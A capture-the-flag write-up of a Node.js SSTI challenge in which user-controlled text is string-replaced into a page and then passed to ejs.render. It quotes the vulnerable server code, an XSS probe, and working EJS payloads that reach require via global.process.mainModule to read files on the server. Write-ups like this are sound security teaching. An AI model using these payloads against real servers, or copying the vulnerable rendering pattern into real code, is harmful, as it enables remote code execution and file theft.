## CTF Writeup: Get Emotional\! (SSTI)

### Challenge Category: Web Exploitation (Server-Side Template Injection)

The goal was to bypass client-side restrictions, inject a malicious payload, and exploit a flaw in the server's templating logic to retrieve the flag from the server's file system.

### 1\. Initial Discovery and Vulnerability Identification

The front-end code revealed an AJAX call to `/setEmoji` that allowed a user to update their "emotion." The initial thought was Cross-Site Scripting (XSS), as the server reflected the input:

```javascript
// Client-side code
$.post('/setEmoji', { emoji: '<img src=x onerror=alert("XSS")>' }, function(response) {
    // Server responded with the raw payload, confirming reflection.
    // Response: {profileEmoji: '<img src=x onerror=alert("XSS")>'}
});
```

However, examining the server-side Node.js code (`server.js`) revealed a critical flaw in the home page rendering logic:

```javascript
// Server-side code
const profilePage = data.replace(/<% profileEmoji %>/g, profile.emoji); 
const renderedHtml = ejs.render(profilePage, { profileEmoji: profile.emoji });
```

The application first uses a simple **string replacement** to insert the user-controlled `profile.emoji` into the page content, and **then** it passes the resulting string to the **EJS template engine** (`ejs.render`).

This process allowed us to inject valid EJS tags (`<%= ... %>` or `<% ... %>`), turning the reflected XSS into a **Server-Side Template Injection (SSTI)** vulnerability. This allows for execution of arbitrary JavaScript/Node.js code on the server itself.

-----

### 2\. Exploitation Steps (SSTI)

The objective was to craft an EJS payload that would use Node.js functions to read a file, typically the flag.

#### A. Code Execution and Error Handling

1.  **Initial Payload Attempt:** The first attempt to read the flag was blocked by the EJS sandbox:
    ```javascript
    // Payload: <%= require('fs').readFileSync('/flag.txt', 'utf8') %>
    // Server Error: ReferenceError: require is not defined
    ```
2.  **Bypassing the Sandbox:** This error was bypassed by accessing the `require` function through the global object namespace, a common technique in Node.js SSTI:
    ```javascript
    // Corrected Payload: <%= global.process.mainModule.require('fs').readFileSync('/flag.txt', 'utf8') %>
    ```
3.  **File Not Found Error:** This corrected payload confirmed code execution but returned a new error:
    ```javascript
    // Server Error: ENOENT: no such file or directory, open '/flag.txt'
    ```
    This indicated the flag was not at the file system root.

#### B. Final Flag Retrieval

Assuming the flag was placed in the application's current working directory, the final payload was crafted to look for a relative file path (`flag.txt`). The output tag (`<%= ... %>`) was used to ensure the file contents were printed to the resulting HTML.

1.  **Final SSTI Payload:**
    ```javascript
    const finalPayload = "<%= global.process.mainModule.require('fs').readFileSync('flag.txt', 'utf8') %>";
    ```
2.  **Injection:** The payload was injected via the browser console:
    ```javascript
    $.post('/setEmoji', { emoji: finalPayload });
    ```
3.  **Trigger:** The attacker navigated to the root page (`/`), causing the server to render the page and execute the payload.
4.  **Flag Retrieval:** The `readFileSync` function executed, read the contents of the flag file, and printed the flag directly into the HTML source code.
 |